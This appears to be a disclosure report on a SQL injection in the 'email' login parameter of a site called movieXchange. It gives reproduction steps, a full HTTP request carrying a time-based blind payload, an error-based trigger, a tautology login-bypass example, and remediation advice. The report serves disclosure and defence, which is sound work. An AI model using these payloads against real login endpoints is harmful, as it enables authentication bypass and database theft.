## Title
movieXchange - Error-Based and Time-Based Blind SQL Injection in Login (`email` POST Parameter)

## Description
**Affected URL:** https://login.pwnedbox.site/index.php?view=login

A SQL Injection vulnerability exists in the `email` POST parameter of the authentication endpoint on `login.pwnedbox.site`. When a user submits login credentials (`action=login`), the application concatenates the `email` parameter directly into a MariaDB `SELECT` SQL query inside `/opt/lampp/htdocs/subdomains/login/index.php` (line `153`) without parameterization or escaping. Appending a single quote (`admin@test.com'`) triggers an uncaught `mysqli_sql_exception` syntax error exposing the backend file path and query structure, and injecting a time-based payload (`admin@test.com'XOR(if(now()=sysdate(),sleep(5*3),0))OR'`) confirms arbitrary SQL execution by delaying the HTTP response by `15,195` milliseconds (`~15` seconds).

## Steps to Reproduce
1. Navigate to `https://login.pwnedbox.site/`, enter `admin@test.com'` into the **Email** field along with any password, and click **Login**.
2. Observe the uncaught MariaDB syntax error (`mysqli_sql_exception`) returned at `https://login.pwnedbox.site/index.php?view=login`, exposing `/opt/lampp/htdocs/subdomains/login/index.php` on line `153`.
3. Capture the `POST /index.php?view=login` request in Burp Suite Repeater and replace the `email` parameter value with a time-based blind SQL injection payload: `action=login&email=admin%40test.com'XOR(if(now()%3dsysdate(),sleep(5%2a3),0))OR'&password=srhrjjtr6j`.
4. Send the modified request and observe in the bottom-right status bar of Burp Repeater that the server response takes `15,195 millis` (`cfOrigin;dur=15180` ms) to return, confirming arbitrary SQL execution on the database server.

## POC (Proof of Concept)
**Target Endpoint:** `https://login.pwnedbox.site/index.php?view=login`

**Error-Based Trigger Input (`email` parameter):**
```text
admin@test.com'
```

**Error Output:**
```text
Fatal error: Uncaught mysqli_sql_exception: You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near 'admin@test.com''' at line 1 in /opt/lampp/htdocs/subdomains/login/index.php:153 Stack trace: #0 /opt/lampp/htdocs/subdomains/login/index.php(153): mysqli_query(Object(mysqli), 'SELECT * FROM m...') #1 {main} thrown in /opt/lampp/htdocs/subdomains/login/index.php on line 153
```

**Time-Based Blind SQLi HTTP Request:**
```http
POST /index.php?view=login HTTP/2
Host: login.pwnedbox.site
Cookie: PHPSESSID=2716d6c62409dc3553e2c52fd5d2fc65
Content-Type: application/x-www-form-urlencoded
Content-Length: 100

action=login&email=admin%40test.com'XOR(if(now()%3dsysdate(),sleep(5%2a3),0))OR'&password=srhrjjtr6j
```

**Response Timing Confirmation:**
```http
HTTP/2 200 OK
Server-Timing: cfCacheStatus;desc="DYNAMIC"
Server-Timing: cfEdge;dur=9,cfOrigin;dur=15180
```
*(Total response time: `15,195` milliseconds)*

**Visual Evidence:**
- movieXchange login portal (`login.pwnedbox.site`) submitting `admin@test.com'` in the **Email** field.
  <img width="1855" height="703" alt="Screenshot 2026-12-06 184153" src="https://github.com/user-attachments/assets/ed4e5575-0541-4d81-a85e-69c677ee08da" /><br><br>

- Browser error response displaying `Fatal error: Uncaught mysqli_sql_exception` with stack trace at `/opt/lampp/htdocs/subdomains/login/index.php:153`.
  <img width="1827" height="177" alt="Screenshot 2026-12-06 184201" src="https://github.com/user-attachments/assets/1e646f35-4ace-4a11-9558-ec365510c04b" /><br><br>

- Burp Suite Repeater executing `POST /index.php?view=login` with `sleep(5*3)` injected into `email` and recording a `15,195 millis` (`15.2s`) response delay.
  <img width="1917" height="935" alt="image" src="https://github.com/user-attachments/assets/f9489dc0-a7aa-4ea3-984d-2b12d93a39bd" /><br>


## Impact
Because untrusted user input in the `email` login field is interpolated directly into backend SQL queries:
- **Authentication Bypass & Account Takeover:** Attackers can bypass login authentication entirely (e.g., via tautology payloads such as `' OR 1=1 -- -`) to log in as administrative or privileged enterprise film portal users without valid passwords.
- **Full Database Compromise:** Attackers can enumerate and exfiltrate sensitive records from the MariaDB database—including user password hashes, session tokens, and portal data—using error-based or blind SQL injection techniques.

## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor `/opt/lampp/htdocs/subdomains/login/index.php` (line `153`) to use `mysqli_prepare()` or PDO prepared statements with bound parameters (`mysqli_stmt_bind_param($stmt, "s", $email)`) rather than concatenating `$_POST['email']` into the SQL query string. 2. **Validate Email Input Format:** Validate `email` using `filter_var($email, FILTER_VALIDATE_EMAIL)` prior to querying the database.
3. **Disable Verbose Error Reporting in Production:** Set `display_errors = Off` in `php.ini` and handle `mysqli_sql_exception` exceptions gracefully so internal server paths, line numbers, and SQL query fragments are never disclosed in HTTP responses.
